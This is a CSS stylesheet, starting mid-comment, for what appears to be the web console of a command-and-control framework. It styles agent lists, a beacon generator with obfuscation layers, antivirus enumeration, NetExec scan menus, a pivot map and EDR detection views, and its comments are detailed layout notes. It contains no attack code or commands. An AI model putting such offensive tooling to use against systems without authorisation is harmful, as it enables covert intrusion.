   with nothing to scroll. overflow is hidden because the terminal inside is
   a whole number of rows and the host is not. */
.opshell-live{display:flex;flex-direction:column;min-height:100%}
/* The terminal's box. On a wrapper and never on #opshell-term: opshellMeasure
   reads the host's rect once for the cols and rows it sends to /stream, so
   padding or a border there reports room the terminal does not have and
   overflow:hidden clips the surplus. The wrapper passes the flex chain on:
   flex:1 takes what the strip and the footnote leave, display:flex hands it
   to the host's flex:1. Its 8px padding and 1px border are what the
   measured 154x49 at 1440x900 already paid for. */
.opshell-screen{flex:1;min-height:0;display:flex;padding:8px;border:1px solid var(--border);border-radius:6px;background:var(--sunken);margin-bottom:8px}
#opshell-term{flex:1;min-height:72px;overflow:hidden}
/* The body's scrollbar is the house's. The terminal's own stays the
   vendored grey, because its stylesheet is hash-pinned (static/VENDOR.md). */
#opshell-body::-webkit-scrollbar{width:6px}
#opshell-body::-webkit-scrollbar-thumb{background:var(--red-dim);border-radius:3px}
/* The shell's own buttons and picker. `.fd-btn` is not borrowed: it is the
   file browser's, it is display:flex (two of them side by
   side stack), and its --bg2 and --bg3 are defined nowhere. */
.opshell-btn{
  display:inline-flex;align-items:center;gap:4px;padding:4px 10px;
  border:1px solid var(--border);border-radius:4px;
  background:rgba(255,255,255,0.04);color:var(--text);
  font-family:var(--sans);font-size:11px;cursor:pointer;transition:all 0.15s;
}
.opshell-btn:hover{background:rgba(255,26,26,0.15);border-color:var(--red-dim);color:var(--red)}
.opshell-btn-primary{background:rgba(255,26,26,0.12);border-color:var(--red-dim)}
.opshell-pick{
  padding:4px 8px;margin:0 4px;background:var(--surface2);color:var(--text);
  border:1px solid var(--border);border-radius:4px;
  font-family:var(--mono);font-size:11px;cursor:pointer;transition:all 0.15s;
}
.opshell-pick:hover,.opshell-pick:focus{border-color:var(--red-dim);outline:none}
/* The picker's own row. Its label used to inherit the body's 13px and so
   stood larger than the 11px control it names, with nothing between that
   row and the sentence under it -- seen in the browser on 2026-11-24. */
.opshell-row{
  display:flex;align-items:center;gap:8px;flex-wrap:wrap;
  margin:0 0 8px;font-size:11px;color:var(--text2);
}

/* The card, parked.
   The dock sits in the sidebar under .agent-list and never inside it:
   `refreshAgents` assigns #agent-list.innerHTML every three seconds, which
   takes every child of the list with it, so a parked card tidied in there
   would vanish at the next refresh and leave the hidden card with nothing
   to bring it back. flex:none, because .agent-list is the flex:1 that eats
   the column.
   The border is --red-dim, which is also .agent-card.active's (:4295), so
   this is told from a selected agent by spanning the sidebar edge to edge
   with no radius -- a tray under the list rather than a row in it -- by
   the >_ glyph, by its monospace, and by having no status dot. Its
   background is the panel grey and not the selected card's red tint, for
   the same reason. Seen side by side in the browser against a selected
   agent, which is the only place that comparison can be made.
   A row of real buttons and not one button with an onclick div in it: the
   restore takes the whole row, and the ✕ that dismisses a remnant is its
   own button beside it. The ✕ borrows .opshell-ctl from the card's header,
   because it is the same control, one size down for the sidebar's type. */
.opshell-dock{flex:none}
.opshell-parked{
  display:flex;align-items:stretch;width:100%;
  border:1px solid var(--red-dim);background:var(--surface2);
  font-family:var(--mono);font-size:11px;color:var(--text);
}
.opshell-parked > button{
  background:none;border:none;color:inherit;font:inherit;cursor:pointer;
}
.opshell-parked-restore{
  flex:1;min-width:0;display:flex;align-items:center;gap:8px;
  padding:10px 12px;text-align:left;
}
.opshell-parked .opshell-ctl{flex:none;font-size:14px;padding:0 10px}

/* Notification bell */
.bell-wrap{position:relative;margin-left:8px}
.bell-btn{
  display:inline-flex;align-items:center;justify-content:center;
  background:rgba(255,255,255,0.03);border:1px solid var(--hair);cursor:pointer;
  font-size:16px;line-height:1;color:var(--text2);padding:6px;position:relative;
  border-radius:6px;transition:all 0.15s;
}
.bell-btn:hover{color:var(--red);border-color:var(--red-dim);background:rgba(255,26,26,0.1)}
.bell-badge{
  position:absolute;top:0;right:0;min-width:15px;height:15px;
  background:var(--red);color:#fff;font-size:9px;font-weight:700;
  border-radius:8px;display:flex;align-items:center;justify-content:center;
  padding:0 4px;pointer-events:none;
}
.bell-badge:empty,.bell-badge[data-count="0"]{display:none}
.notif-panel{
  position:absolute;top:calc(100% + 8px);right:0;width:360px;max-height:480px;
  background:var(--raised);border:1px solid var(--border);border-radius:8px;
  backdrop-filter:var(--glass);-webkit-backdrop-filter:var(--glass);
  box-shadow:0 8px 32px rgba(0,0,0,0.6);display:none;z-index:200;
  flex-direction:column;overflow:hidden;
}
.notif-panel.open{display:flex}
.notif-header{
  display:flex;align-items:center;padding:10px 14px;
  border-bottom:1px solid var(--border);
}
.notif-header span{flex:1;font-size:12px;font-weight:700;color:var(--text);text-transform:uppercase;letter-spacing:0.05em}
.notif-header button{
  background:none;border:none;color:var(--text2);cursor:pointer;font-size:11px;
  padding:3px 8px;border-radius:4px;
}
.notif-header button:hover{color:var(--red);background:rgba(255,26,26,0.1)}
.notif-list{flex:1;overflow-y:auto;padding:4px 0}
.notif-list::-webkit-scrollbar{width:4px}
.notif-list::-webkit-scrollbar-thumb{background:var(--red-dim);border-radius:2px}
.notif-item{
  display:flex;gap:10px;padding:10px 14px;border-bottom:1px solid rgba(255,255,255,0.03);
  transition:background 0.1s;
}
.notif-item:hover{background:rgba(255,26,26,0.04)}
.notif-item.unread{background:rgba(255,26,26,0.06)}
.notif-item .ni-icon{font-size:15px;flex-shrink:0;margin-top:2px;color:var(--text2)}
.notif-item.t-success .ni-icon{color:var(--green)}
.notif-item.t-warning .ni-icon{color:var(--orange)}
.notif-item.t-error .ni-icon{color:#ff6666}
.notif-item.t-info .ni-icon{color:var(--red)}
.notif-item .ni-body{flex:1;min-width:0}
.notif-item .ni-title{font-size:12px;font-weight:600;color:var(--text)}
.notif-item .ni-msg{font-size:11px;color:var(--text2);margin-top:1px;word-break:break-word}
.notif-item .ni-time{font-size:10px;color:var(--text2);flex-shrink:0;margin-top:1px}
.notif-item.t-success .ni-title{color:var(--green)}
.notif-item.t-warning .ni-title{color:var(--orange)}
.notif-item.t-error .ni-title{color:#ff6666}
.notif-item.t-info .ni-title{color:var(--red)}
.notif-empty{padding:30px;text-align:center;color:var(--text2);font-size:12px}

/* Settings gear */
.gear-wrap{position:relative;margin-left:4px}
.gear-btn{
  display:inline-flex;align-items:center;justify-content:center;
  background:rgba(255,255,255,0.03);border:1px solid var(--hair);cursor:pointer;
  font-size:16px;line-height:1;color:var(--text2);padding:6px;border-radius:6px;
  transition:color 0.15s,border-color 0.15s,background 0.15s;
}
.gear-btn:hover{color:var(--red);border-color:var(--red-dim);background:rgba(255,26,26,0.1)}
.gear-btn .ico{transition:transform 0.3s}
.gear-btn:hover .ico{transform:rotate(45deg)}
.settings-panel{
  position:absolute;top:calc(100% + 8px);right:0;width:400px;
  background:var(--raised);border:1px solid var(--border);border-radius:8px;
  backdrop-filter:var(--glass);-webkit-backdrop-filter:var(--glass);
  box-shadow:0 8px 32px rgba(0,0,0,0.6);display:none;z-index:200;
  flex-direction:column;overflow:hidden;
}
.settings-panel.open{display:flex}
.settings-header{
  display:flex;align-items:center;padding:10px 14px;
  border-bottom:1px solid var(--border);
}
.settings-header span{flex:1;font-size:12px;font-weight:700;color:var(--text);text-transform:uppercase;letter-spacing:0.05em;display:flex;align-items:center;gap:8px}
.settings-header .ico{font-size:15px;color:var(--red)}
.settings-header button{
  background:none;border:none;color:var(--text2);cursor:pointer;font-size:14px;
  padding:3px 8px;border-radius:4px;
}
.settings-header button:hover{color:var(--red);background:rgba(255,26,26,0.1)}
.settings-body{padding:12px 14px;overflow-y:auto;max-height:480px}
.settings-body::-webkit-scrollbar{width:4px}
.settings-body::-webkit-scrollbar-thumb{background:var(--red-dim);border-radius:2px}
.cfg-section{margin-bottom:16px}
.cfg-section-title{
  font-size:11px;font-weight:700;color:var(--red);text-transform:uppercase;
  letter-spacing:0.06em;margin-bottom:8px;padding-bottom:4px;
  border-bottom:1px solid var(--border);
  display:flex;align-items:center;gap:7px;
}
.cfg-row{
  display:flex;align-items:center;padding:5px 0;gap:10px;font-size:12px;
}
.cfg-row .cfg-label{color:var(--text2);width:100px;flex-shrink:0;text-align:right}
.cfg-row .cfg-value{color:var(--text);font-family:var(--mono);font-size:12px;word-break:break-all;flex:1}
.cfg-row .cfg-value.warn{color:var(--orange)}
.cfg-row .cfg-value.ok{color:var(--green)}
.cfg-row .cfg-value.secure{color:var(--green)}
.cfg-copy{
  background:none;border:1px solid var(--border);color:var(--text2);
  border-radius:3px;padding:2px 8px;font-size:10px;cursor:pointer;
  font-family:var(--mono);transition:all 0.15s;margin-left:4px;flex-shrink:0;
}
.cfg-copy:hover{border-color:var(--red-dim);color:var(--red)}
.cfg-uptime{
  display:inline-block;padding:2px 8px;background:rgba(51,255,51,0.08);
  border:1px solid var(--green-dim);border-radius:4px;color:var(--green);
  font-family:var(--mono);font-size:11px;
}
.cfg-stat{
  display:inline-flex;align-items:center;gap:6px;padding:6px 12px;
  background:rgba(255,255,255,0.03);border:1px solid var(--border);
  border-radius:6px;font-family:var(--mono);font-size:13px;
}
.cfg-stat .num{font-weight:700;font-size:16px}
.cfg-stats-row{display:flex;gap:10px;margin-top:8px;flex-wrap:wrap}

/* Pivot map */
.pivot-canvas{width:100%;height:100%;display:block;cursor:grab}
.pivot-canvas:active{cursor:grabbing}
.pivot-controls{
  display:flex;gap:6px;margin-bottom:8px;flex-wrap:wrap;flex-shrink:0;position:relative;
}
.pivot-controls button{
  padding:5px 12px;background:var(--surface2);color:var(--text);border:1px solid var(--border);
  border-radius:5px;font-size:11px;cursor:pointer;font-family:var(--sans);transition:all 0.15s;
  display:inline-flex;align-items:center;gap:6px;
}
.pivot-controls button:hover{background:rgba(255,26,26,0.15);border-color:var(--red-dim);color:var(--red)}
.pivot-legend{
  display:flex;gap:14px;padding:6px 0;font-size:11px;color:var(--text2);flex-wrap:wrap;flex-shrink:0;
}
.pivot-legend span{display:flex;align-items:center;gap:4px}
.pivot-legend .dot{width:10px;height:10px;border-radius:50%;display:inline-block}
.pivot-tooltip{
  position:absolute;z-index:300;
  background:var(--raised);border:1px solid rgba(85,136,204,0.4);
  backdrop-filter:var(--glass);-webkit-backdrop-filter:var(--glass);
  border-radius:8px;padding:0;min-width:260px;max-width:360px;
  box-shadow:0 8px 32px rgba(0,0,0,0.7),0 0 20px rgba(85,136,204,0.1);
  font-family:var(--mono);font-size:12px;color:var(--text);
  pointer-events:auto;animation:tooltip-in 0.15s ease-out;overflow:hidden;
}
@keyframes tooltip-in{from{opacity:0;transform:translateY(4px)}to{opacity:1;transform:translateY(0)}}
.pivot-tooltip .tt-header{
  display:flex;align-items:center;gap:8px;padding:10px 14px;
  background:rgba(85,136,204,0.08);border-bottom:1px solid rgba(85,136,204,0.15);
}
.pivot-tooltip .tt-header .tt-dot{width:10px;height:10px;border-radius:50%;flex-shrink:0}
.pivot-tooltip .tt-header .tt-title{font-weight:700;font-size:13px;flex:1;color:#fff}
.pivot-tooltip .tt-header .tt-close{
  background:none;border:none;color:var(--text2);cursor:pointer;font-size:14px;padding:2px 4px;
}
.pivot-tooltip .tt-header .tt-close:hover{color:var(--red)}
.pivot-tooltip .tt-body{padding:10px 14px}
.pivot-tooltip .tt-row{display:flex;padding:3px 0;gap:8px}
.pivot-tooltip .tt-lbl{color:var(--text2);width:70px;flex-shrink:0;text-align:right;font-size:11px}
.pivot-tooltip .tt-val{color:var(--text);word-break:break-all;font-size:11px}
.pivot-tooltip .tt-val.highlight{color:var(--green)}
.pivot-tooltip .tt-val.warn{color:var(--orange)}
.pivot-tooltip .tt-section{
  font-size:10px;text-transform:uppercase;letter-spacing:0.06em;
  color:var(--text2);padding:8px 0 3px;border-top:1px solid rgba(255,255,255,0.05);
  margin-top:4px;
}
.pivot-tooltip .tt-ports{display:flex;flex-wrap:wrap;gap:4px;padding:4px 0}
.pivot-tooltip .tt-port{
  padding:2px 7px;background:rgba(85,136,204,0.12);border:1px solid rgba(85,136,204,0.25);
  border-radius:3px;font-size:10px;color:var(--text);
}
.pivot-tooltip .tt-port.critical{border-color:rgba(255,100,100,0.4);background:rgba(255,100,100,0.08);color:#ff8888}
.pivot-tooltip .tt-port.ssl{border-color:rgba(68,221,170,0.4);background:rgba(68,221,170,0.08);color:#44ddaa}
.pivot-tooltip .tt-banner{
  font-size:10px;color:var(--text2);padding:3px 0;word-break:break-all;line-height:1.5;
}
.pivot-tooltip .tt-banner.ssl{
  background:rgba(68,221,170,0.04);border-left:2px solid rgba(68,221,170,0.3);
  padding:4px 8px;margin:3px 0;border-radius:2px;
}

/* Log viewer */
.log-controls{display:flex;gap:6px;margin-bottom:8px;flex-wrap:wrap;flex-shrink:0}
.log-controls button,.log-controls select{
  padding:4px 10px;background:var(--surface2);color:var(--text);
  border:1px solid var(--border);border-radius:4px;font-size:11px;cursor:pointer;
  font-family:var(--sans);transition:all 0.15s;
}
.log-controls button:hover{background:rgba(255,26,26,0.15);border-color:var(--red-dim);color:var(--red)}
.log-controls button.active{background:rgba(255,26,26,0.2);border-color:var(--red);color:var(--red)}
.log-entry{
  display:flex;gap:8px;padding:4px 0;border-bottom:1px solid rgba(255,255,255,0.03);
  font-size:11px;line-height:1.5;font-family:var(--mono);
}
.log-entry:hover{background:rgba(255,255,255,0.02)}
.log-ts{color:var(--text2);white-space:nowrap;flex-shrink:0;width:140px}
.log-cat{
  padding:1px 6px;border-radius:3px;font-size:10px;font-weight:700;
  text-transform:uppercase;white-space:nowrap;flex-shrink:0;min-width:70px;text-align:center;
}
.log-cat.REGISTER{background:rgba(51,255,51,0.12);color:#33ff33}
.log-cat.RECONNECT{background:rgba(51,200,255,0.12);color:#33ccff}
.log-cat.TASK{background:rgba(255,215,0,0.12);color:#ffd700}
.log-cat.DISPATCH{background:rgba(255,165,0,0.12);color:#ffaa33}
.log-cat.RESULT{background:rgba(85,136,204,0.12);color:#5588cc}
.log-cat.DOWNLOAD{background:rgba(187,102,204,0.12);color:#bb66cc}
.log-cat.STARTUP{background:rgba(255,26,26,0.12);color:var(--red)}
.log-cat.ERROR{background:rgba(255,50,50,0.15);color:#ff5555}
.log-agent{color:var(--green);white-space:nowrap;flex-shrink:0}
.log-msg{color:var(--text);word-break:break-all;flex:1}

/* AV enum dialog */
.avenum-form{display:flex;flex-direction:column;gap:8px}
.avenum-form label{display:flex;flex-direction:column;gap:2px;font-size:11px;color:var(--text2)}
/* Every field in a dialog, not three of the input types.
   The old selector list named text, password and a bare input -- so the
   generator's `type="number"` interval and jitter and its `<select>` proxy
   mode kept the browser's WHITE boxes, which is visible in
   docs/screenshots/02_beacon_generator.png from before this round: four
   white fields in a black panel. The tick box, the radio and the range
   are excluded because a text field's padding and background is the
   wrong shape for them, not because they are left native: they are drawn
   page-wide beside `.ico`, since 2026-12-05. Given this rule's background
   and padding the range drew its remainder white, which the same figure
   shows dark. */
.avenum-form input:not([type="checkbox"]):not([type="radio"]):not([type="range"]),
.avenum-form select,
.avenum-form textarea{
  padding:6px 8px;background:var(--sunken);color:var(--text);
  border:1px solid var(--border);border-radius:5px;font-size:12px;
  font-family:var(--mono);
}
.avenum-form input:focus,.avenum-form select:focus,.avenum-form textarea:focus{
  border-color:var(--red-dim);outline:none;
}
.ave-check{flex-direction:row !important;align-items:center;gap:6px !important}
.ave-run{
  margin-top:4px;padding:8px 16px;background:rgba(255,26,26,0.14);color:var(--red);
  border:1px solid var(--red-dim);border-radius:5px;cursor:pointer;font-weight:700;font-size:12px;
  display:inline-flex;align-items:center;gap:7px;transition:all 0.15s;
}
.ave-run:hover{background:rgba(255,26,26,0.2)}

/* NXC scan menu */
.nxc-menu{
  position:absolute;top:calc(100% + 6px);left:0;z-index:130;
  background:var(--raised);border:1px solid var(--olive-dim);border-radius:8px;
  backdrop-filter:var(--glass);-webkit-backdrop-filter:var(--glass);
  padding:6px 0;min-width:268px;max-height:72vh;overflow-y:auto;
  box-shadow:0 12px 36px rgba(0,0,0,0.6);
}
.nxc-title{
  display:flex;align-items:center;gap:7px;padding:6px 13px 8px;margin-bottom:4px;
  font-weight:700;font-size:10px;text-transform:uppercase;letter-spacing:0.09em;
  color:var(--olive);border-bottom:1px solid var(--hair);
}
.nxc-section{padding:8px 12px 2px;font-size:10px;color:var(--text2);text-transform:uppercase;letter-spacing:0.05em;font-weight:600}
.nxc-menu button{
  display:block;width:100%;text-align:left;padding:5px 12px;
  background:none;border:none;color:var(--text);font-size:11px;cursor:pointer;
}
.nxc-menu button:hover{background:var(--olive-glow);color:var(--olive)}
.nxc-host-pick{padding:4px 12px}
.nxc-host-pick select{
  width:100%;padding:3px 6px;background:var(--sunken);color:var(--text);
  border:1px solid var(--border);border-radius:3px;font-size:11px;
}
.nxc-custom{display:flex;gap:4px;padding:4px 12px}
.nxc-custom input{
  flex:1;padding:3px 6px;background:var(--sunken);color:var(--text);
  border:1px solid var(--border);border-radius:3px;font-size:11px;
}
/* `width:auto` because `.nxc-menu button` above says `width:100%`, which
   is right for the menu's entries -- they are full-width rows -- and
   wrong for this one, where the button is a flex item beside a field and
   100% becomes its flex base size. With `flex-shrink:0` alone it then
   refused to give any of that back: measured in Chrome at a 268px row,
   the field came out 14px wide and the button 244px, which is what
   docs/screenshots/16_nxc.png has shown as a small dark square beside
   the word Run. 196px and 44px with this. */
.nxc-custom button{flex:none;width:auto}
.nxc-note{padding:6px 12px;font-size:10px;color:var(--text2);font-style:italic;border-top:1px solid var(--border);margin-top:4px}

/* Process view with EDR detection */
.proc-summary{padding:10px 12px;border-bottom:1px solid var(--border)}
.proc-alert{display:flex;align-items:center;gap:8px;margin-bottom:8px}
.proc-alert-ico{font-size:18px;color:#ff5555}
.proc-alert-title{font-weight:700;font-size:13px;color:#ff5555}
.proc-detections{display:flex;flex-wrap:wrap;gap:4px;margin-bottom:8px}
.proc-det{
  display:flex;align-items:center;gap:6px;padding:4px 8px;
  background:var(--bg2);border-radius:3px;font-size:11px;
}
.proc-det-name{color:var(--text);font-weight:600}
.proc-det-tag{padding:1px 5px;border-radius:2px;font-size:10px;font-weight:600}
.proc-det-sev{font-size:10px;text-transform:uppercase}
.proc-beacon-info{font-size:11px;color:#FFD700;padding:4px 0}
.proc-list{font-family:monospace;font-size:11px;padding:4px 0}
.proc-line{padding:1px 12px;white-space:pre;overflow-x:auto;color:var(--text)}
.proc-line:hover{background:rgba(255,255,255,0.03)}
.proc-header{color:var(--text2);font-weight:700;position:sticky;top:0;background:var(--surface2);backdrop-filter:var(--glass);-webkit-backdrop-filter:var(--glass);border-bottom:1px solid var(--border)}
.proc-beacon{background:rgba(255,215,0,0.08);color:#FFD700;font-weight:700}
.proc-flagged{background:rgba(255,50,50,0.06)}
.proc-tag{
  display:inline-block;padding:0 5px;border-radius:2px;font-size:9px;
  font-family:var(--font);vertical-align:middle;margin-left:6px;font-weight:600;
}
.proc-tag.beacon{background:rgba(255,215,0,0.15);color:#FFD700}

/* Netstat view */
.ns-summary{display:flex;gap:8px;padding:10px 12px;border-bottom:1px solid var(--border);flex-wrap:wrap}
.ns-stat{
  display:flex;flex-direction:column;align-items:center;
  padding:6px 14px;border-radius:4px;background:var(--bg2);min-width:60px;
}
.ns-num{font-size:18px;font-weight:700;color:var(--text);font-variant-numeric:tabular-nums}
.ns-lbl{font-size:10px;color:var(--text2);margin-top:2px}
.ns-stat.listen .ns-num{color:var(--green)}
.ns-stat.active .ns-num{color:#42a5f5}
.ns-stat.warn .ns-num{color:var(--orange)}
.ns-section{margin:4px 0}
.ns-title{padding:6px 12px;font-size:11px;font-weight:700;color:var(--text2);text-transform:uppercase;letter-spacing:0.05em}
.ns-table{width:100%;border-collapse:collapse;font-size:11px}
.ns-table th{
  text-align:left;padding:4px 8px;color:var(--text2);font-weight:600;
  border-bottom:1px solid var(--border);position:sticky;top:0;
  background:var(--surface2);
  backdrop-filter:var(--glass);-webkit-backdrop-filter:var(--glass);
}
.ns-table td{padding:4px 8px;border-bottom:1px solid rgba(255,255,255,0.04);color:var(--text)}
.ns-table tr:hover td{background:rgba(255,255,255,0.03)}
.ns-row-warn td{background:rgba(255,152,0,0.05)}
.ns-row-warn:hover td{background:rgba(255,152,0,0.1)}
.ns-addr{font-family:monospace;white-space:nowrap}
.ns-tag{
  display:inline-block;padding:1px 6px;border-radius:3px;font-size:10px;
  margin:1px 2px;white-space:nowrap;
}
.ns-tag.svc{background:rgba(66,165,245,0.12);color:#42a5f5}
.ns-tag.listen{background:rgba(0,200,83,0.1);color:var(--green)}
.ns-tag.active{background:rgba(66,165,245,0.1);color:#42a5f5}
.ns-tag.highlight{background:rgba(255,215,0,0.12);color:#ffd700}
.ns-tag.warn{background:rgba(255,80,40,0.15);color:#ff6644}

/* Server log drawer */
.srvlog-drawer{
  position:fixed;top:0;right:0;bottom:0;width:480px;max-width:90vw;
  background:var(--sunken);border-left:1px solid var(--border);
  backdrop-filter:var(--glass-strong);-webkit-backdrop-filter:var(--glass-strong);
  display:flex;flex-direction:column;z-index:9998;
  transform:translateX(100%);transition:transform 0.2s ease;
  box-shadow:-4px 0 20px rgba(0,0,0,0.3);
}
.srvlog-drawer.open{transform:translateX(0)}
.srvlog-header{
  display:flex;align-items:center;justify-content:space-between;
  padding:12px 16px;border-bottom:1px solid var(--border);
  font-weight:700;font-size:13px;color:var(--text);flex-shrink:0;
}
.srvlog-header span{display:flex;align-items:center;gap:9px}
.srvlog-header .ico{font-size:16px;color:var(--red)}
.srvlog-header button{
  background:none;border:none;color:var(--text2);cursor:pointer;font-size:16px;
  padding:4px 8px;border-radius:4px;
}
.srvlog-header button:hover{color:var(--red);background:rgba(255,26,26,0.1)}
.srvlog-controls{
  display:flex;gap:4px;padding:8px 12px;flex-wrap:wrap;
  border-bottom:1px solid var(--border);flex-shrink:0;
}
.srvlog-controls button{
  background:var(--surface2);border:1px solid var(--border);color:var(--text2);
  padding:3px 8px;border-radius:3px;font-size:11px;cursor:pointer;
}
.srvlog-controls button:hover{color:var(--text);border-color:var(--text2)}
.srvlog-controls button.active{color:var(--red);border-color:var(--red-dim);background:rgba(255,26,26,0.08)}
.srvlog-body{flex:1;overflow-y:auto;min-height:0;padding:4px 0}
.srvlog-body::-webkit-scrollbar{width:6px}
.srvlog-body::-webkit-scrollbar-thumb{background:var(--red-dim);border-radius:3px}

/* Scrollbar */
.agent-list::-webkit-scrollbar{width:4px}
.agent-list::-webkit-scrollbar-thumb{background:var(--red-dim);border-radius:2px}

/* Beacon Generator */
.bgen-result{margin-top:12px;display:flex;flex-direction:column;gap:8px}
.bgen-tab-bar{display:flex;gap:0;border-bottom:1px solid rgba(255,255,255,0.08)}
.bgen-tab{
  padding:6px 14px;font-size:11px;cursor:pointer;border:none;
  background:none;color:var(--text2);border-bottom:2px solid transparent;
}
.bgen-tab.active{color:var(--red);border-bottom-color:var(--red)}
.bgen-tab:hover{color:var(--text)}
.bgen-code{
  background:var(--sunken);border:1px solid var(--hair);
  border-radius:4px;padding:10px;font-family:monospace;font-size:11px;
  color:var(--green);word-break:break-all;white-space:pre-wrap;
  max-height:200px;overflow-y:auto;user-select:all;cursor:text;line-height:1.5;
}
.bgen-meta{display:flex;gap:16px;font-size:10px;color:var(--text2);padding:4px 0}
.bgen-meta span{display:flex;align-items:center;gap:4px}
.bgen-copy{
  padding:6px 16px;background:rgba(255,26,26,0.12);border:1px solid var(--red-dim);
  border-radius:4px;color:var(--red);cursor:pointer;font-size:11px;align-self:flex-end;
}
.bgen-copy:hover{background:rgba(255,26,26,0.2)}
.bgen-layers{display:flex;align-items:center;gap:8px}
.bgen-layers input[type=range]{flex:1}
.bgen-layers .bgen-lval{font-size:12px;color:var(--red);min-width:18px;text-align:center}
.bgen-protocols{display:flex;gap:14px;padding:4px 0}
/* The protocol line's own note. It carried these three declarations in a
   `style=` attribute until 2026-12-05, which put the look of one line of
   the beacon generator somewhere no stylesheet reader -- and no re-skin
   -- can reach. Same size and same secondary tone as every other note in
   the page. */
.bgen-proto-note{font-size:10px;color:var(--text2);margin:2px 0 6px}
.bgen-proto-label{display:flex;align-items:center;gap:5px;font-size:11px;color:var(--text);cursor:pointer;flex-direction:row !important}
.bgen-proto-opts{margin:4px 0 2px;padding:4px 0 2px;border-left:2px solid var(--border);padding-left:10px}
.bgen-proto-opts label{margin-bottom:4px}
.bgen-delivery{display:flex;gap:12px;padding:2px 0}
.bgen-dlabel{
  display:flex;align-items:center;gap:5px;font-size:11px;color:var(--text);
  cursor:pointer;flex-direction:row !important;
}
.bgen-dlabel.disabled{color:var(--text2);cursor:not-allowed;opacity:0.5}
.bgen-deob-chain{display:flex;flex-direction:column;gap:0;overflow-y:auto;padding:4px 0}
.bgen-deob-step{border:1px solid rgba(255,255,255,0.06);overflow:hidden}
.bgen-deob-step:first-child{border-radius:4px 4px 0 0}
.bgen-deob-step:last-child{border-radius:0 0 4px 4px}
.bgen-deob-step+.bgen-deob-step{border-top:none}
.bgen-deob-step.raw{border-color:rgba(68,221,170,0.25)}
.bgen-deob-hdr{
  display:flex;align-items:center;justify-content:space-between;
  padding:7px 10px;background:rgba(255,255,255,0.03);cursor:pointer;user-select:none;
}
.bgen-deob-hdr:hover{background:rgba(255,255,255,0.06)}
.bgen-deob-badge{
  font-size:10px;font-weight:700;text-transform:uppercase;letter-spacing:0.05em;
  padding:2px 8px;border-radius:3px;background:rgba(255,26,26,0.12);color:var(--red);
}
.bgen-deob-step.raw .bgen-deob-badge{background:rgba(68,221,170,0.12);color:var(--green)}
.bgen-deob-right{display:flex;align-items:center;gap:8px}
.bgen-deob-size{font-size:10px;color:var(--text2)}
.bgen-deob-chevron{font-size:10px;color:var(--text2);transition:transform .2s}
.bgen-deob-step.open .bgen-deob-chevron{transform:rotate(90deg)}
.bgen-deob-body{display:none;border-top:1px solid rgba(255,255,255,0.04)}
.bgen-deob-step.open .bgen-deob-body{display:block}
.bgen-deob-body .bgen-code{border:none;border-radius:0;max-height:350px}
.bgen-deob-desc{font-size:10px;color:var(--text2);padding:6px 10px 0;letter-spacing:0.02em}
.c2pe-overlay{position:fixed;inset:0;background:rgba(4,6,11,0.62);backdrop-filter:var(--glass-strong);-webkit-backdrop-filter:var(--glass-strong);z-index:10000;display:flex;align-items:center;justify-content:center}
.c2pe-panel{background:var(--surface);border:1px solid var(--border);border-radius:10px;backdrop-filter:var(--glass);-webkit-backdrop-filter:var(--glass);box-shadow:0 18px 54px rgba(0,0,0,0.62);width:95vw;height:90vh;display:flex;flex-direction:column;overflow:hidden;position:relative}
.c2pe-topbar{display:flex;align-items:center;gap:12px;padding:10px 46px 10px 16px;border-bottom:1px solid var(--hair);flex-shrink:0}
.c2pe-topbar h2{margin:0;font-size:14px;font-weight:700;color:var(--text);flex:1;display:flex;align-items:center;gap:9px}
.c2pe-topbar h2 .ico{font-size:17px;color:var(--red)}
.c2pe-topbar button{display:inline-flex;align-items:center;gap:6px;background:var(--surface2);border:1px solid var(--hair);color:var(--text);padding:5px 12px;border-radius:5px;cursor:pointer;font-size:11px;font-family:inherit;transition:all 0.15s}
.c2pe-topbar button:hover{background:rgba(255,255,255,0.06)}
.c2pe-topbar .c2pe-lint-btn{border-color:rgba(255,26,26,0.4);color:var(--red)}
.c2pe-topbar .c2pe-lint-btn:hover{background:rgba(255,26,26,0.1)}
.c2pe-close,.c2pe-lib-close{
  position:absolute;top:10px;right:12px;background:none;
  border:1px solid transparent;border-radius:5px;padding:4px 6px;
  color:var(--text2);font-size:14px;line-height:1;cursor:pointer;z-index:2;
  transition:all 0.15s;
}
.c2pe-close:hover,.c2pe-lib-close:hover{
  color:var(--red);border-color:var(--red-dim);background:rgba(255,26,26,0.1);
}
.c2pe-body{display:flex;flex:1;overflow:hidden}
.c2pe-editor-wrap{flex:1;display:flex;flex-direction:column;min-width:0}
.c2pe-edit-container{flex:1;position:relative;overflow:hidden;background:var(--sunken)}
.c2pe-edit-container pre,.c2pe-edit-container textarea{position:absolute;inset:0;margin:0;padding:12px 12px 12px 48px;font-family:'Cascadia Code','Fira Code','SF Mono',monospace;font-size:12px;line-height:1.6;tab-size:4;white-space:pre;overflow:auto;border:none;outline:none;resize:none}
.c2pe-edit-container pre{color:var(--text);pointer-events:none;z-index:1}
.c2pe-edit-container textarea{color:transparent;caret-color:var(--text);background:transparent;z-index:2;-webkit-text-fill-color:transparent}
.c2pe-lines{position:absolute;left:0;top:0;bottom:0;width:40px;padding:12px 6px 12px 0;text-align:right;white-space:pre;font-family:'Cascadia Code','Fira Code','SF Mono',monospace;font-size:12px;line-height:1.6;color:var(--text2);opacity:0.4;pointer-events:none;z-index:3;overflow:hidden;user-select:none}
.c2pe-lint-bar{flex-shrink:0;max-height:160px;overflow-y:auto;border-top:1px solid rgba(255,255,255,0.08);padding:6px 12px;font-size:11px}
.c2pe-lint-bar:empty{display:none}
.c2pe-lint-item{display:flex;align-items:center;gap:8px;padding:2px 0;cursor:pointer}
.c2pe-lint-item:hover{background:rgba(255,255,255,0.04)}
.c2pe-lint-item .line{color:var(--blue);min-width:48px;font-family:monospace;font-size:10px}
.c2pe-lint-item .sev-error{color:var(--red)}
.c2pe-lint-item .sev-warning{color:var(--orange)}
.c2pe-lint-item .sev-info{color:var(--blue)}
.c2pe-lint-item .msg{color:var(--text);flex:1}
.c2pe-lint-summary{padding:4px 0;font-size:11px;color:var(--text2);border-bottom:1px solid rgba(255,255,255,0.06);margin-bottom:4px}
.c2pe-sidebar{width:320px;flex-shrink:0;border-left:1px solid rgba(255,255,255,0.08);overflow-y:auto;padding:0}
.c2pe-tut-section{border-bottom:1px solid rgba(255,255,255,0.06)}
.c2pe-tut-hdr{display:flex;align-items:center;justify-content:space-between;padding:8px 12px;cursor:pointer;font-size:12px;font-weight:600;color:var(--text);user-select:none}
.c2pe-tut-hdr:hover{background:rgba(255,255,255,0.04)}
